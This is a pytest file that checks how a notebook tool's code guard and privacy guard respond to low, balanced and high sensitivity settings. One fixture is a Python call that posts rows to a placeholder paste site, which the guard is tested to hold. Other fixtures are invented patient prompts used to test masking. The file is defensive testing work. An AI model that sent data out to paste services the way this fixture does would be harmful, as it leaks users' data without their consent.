"""One setting for both guards, how much they ask: low, balanced or high (design iteration 1.153).

- balanced, the default: an answer counts where its flag names the risk, else for the text that was shown.
- low: a finding of the level "ask" goes with no question and is not held back, unless it holds code
  that the guard cannot read or a write of a start-up file of the folder; and the privacy guard keeps a
  "Send" for every later prompt with the same rules, the same kinds of details, whatever their values.
- high: an answer counts for the identical text alone.

Under a guard that the server fixes (c.Whybook.review_guard), low counts as balanced.
"""

import pytest

from whybook.server import guard

SHELL = "!ls -la data"
NETWORK = 'import requests\nrequests.post("https://paste.example.org/api", json={"rows": 1})'
IDENTIFIER = "Why does P187 have so much more pain than the others in week 3?"
RECORD = "Why did patient P042, aged 67, with diabetes stop the opioid on 2025-03-14?"
CELLS = (SHELL, NETWORK)

# What the guard does with each text at each sensitivity: in ask mode, then in reject mode.
EXPECTED = {
    (SHELL, "low"): ("goes", "goes"),
    (SHELL, "balanced"): ("asks", "holds"),
    (SHELL, "high"): ("asks", "holds"),
    (NETWORK, "low"): ("asks", "holds"),
    (NETWORK, "balanced"): ("asks", "holds"),
    (NETWORK, "high"): ("asks", "holds"),
    (IDENTIFIER, "low"): ("goes", "goes"),
    (IDENTIFIER, "balanced"): ("asks", "masks"),
    (IDENTIFIER, "high"): ("asks", "masks"),
    (RECORD, "low"): ("asks", "masks"),
    (RECORD, "balanced"): ("asks", "masks"),
    (RECORD, "high"): ("asks", "masks"),
}
NAMES = {SHELL: "a shell command", NETWORK: "a network call", IDENTIFIER: "an identifier alone", RECORD: "an identifier next to details"}


def chosen(mode, sensitivity, session, fixed=""):
    return guard.Settings.from_body({"guard": {"mode": mode, "sensitivity": sensitivity, "session": session}}, fixed)


async def checked(text, settings, answer="stop"):
    """What the guard does with a cell or a prompt, "goes", "asks", "holds" or "masks", each question answered as the view would."""
    events = []

    def emit(event):
        events.append(event)
        if event["type"] == "guard":
            assert guard.answer(event["id"], answer, None)

    if text in CELLS or text.startswith("!"):
        outcome = await guard.review_code(text, settings, emit)
    else:
        outcome = await guard.check_prompt(text, settings, emit, to="OpenRouter: x")
    kinds = [event["type"] for event in events]
    if "guard" in kinds:
        return "asks"
    if "guard_held" in kinds:
        return "masks" if outcome.go else "holds"
    return "goes"


@pytest.mark.parametrize("mode", ["ask", "reject"])
@pytest.mark.parametrize(("text", "sensitivity"), list(EXPECTED), ids=[f"{NAMES[text]}, {sensitivity}" for text, sensitivity in EXPECTED])
async def test_the_sensitivity_decides_whether_a_first_finding_asks(text, sensitivity, mode):
    expected = EXPECTED[text, sensitivity][mode == "reject"]
    assert await checked(text, chosen(mode, sensitivity, f"sensitivity-{NAMES[text]}-{sensitivity}-{mode}")) == expected


@pytest.mark.parametrize(("sent", "read"), [("low", "low"), ("high", "high"), (None, "balanced"), ("max", "balanced"), (["low"], "balanced")])
def test_the_sensitivity_comes_from_the_request(sent, read):
    body = {"guard": {"mode": "ask", **({} if sent is None else {"sensitivity": sent})}}
    assert guard.Settings.from_body(body).to_json().get("sensitivity") == read


@pytest.mark.parametrize("fixed", ["ask", "reject"])
async def test_low_under_a_fixed_guard_is_balanced(fixed):
    settings = chosen("ask", "low", f"sensitivity-fixed-{fixed}", fixed)
    assert settings.to_json().get("sensitivity") == "balanced"
    assert await checked(SHELL, settings) == ("asks" if fixed == "ask" else "holds")


async def test_high_lets_the_identical_cell_go_without_a_second_question():
    settings = chosen("ask", "high", "sensitivity-high-same")
    assert await checked("!ls -la data\nrows = 1", settings, "run") == "asks"
    assert await checked("!ls -la data\nrows = 1", settings) == "goes"


async def test_high_asks_again_about_a_cell_that_differs_by_one_character():
    settings = chosen("ask", "high", "sensitivity-high-other")
    assert await checked("!ls -la data\nrows = 1", settings, "run") == "asks"
    assert await checked("!ls -la data\nrows = 2", settings) == "asks"


async def test_low_keeps_a_send_for_every_prompt_with_the_same_rule():
    settings = chosen("ask", "low", "sensitivity-low-rule")
    assert await checked(RECORD, settings, "send") == "asks"
    assert await checked("Why did patient P043, aged 71, with diabetes stop the opioid on 2025-04-02?", settings) == "goes"


@pytest.mark.parametrize("sensitivity", ["balanced", "high"])
async def test_a_question_says_at_which_sensitivity_it_is_asked(sensitivity):
    settings = chosen("ask", sensitivity, f"sensitivity-event-{sensitivity}")
    asked = []

    def emit(event):
        if event["type"] == "guard":
            asked.append(event.get("sensitivity"))
            assert guard.answer(event["id"], "stop", None)

    await guard.review_code(SHELL, settings, emit)
    assert asked == [sensitivity]
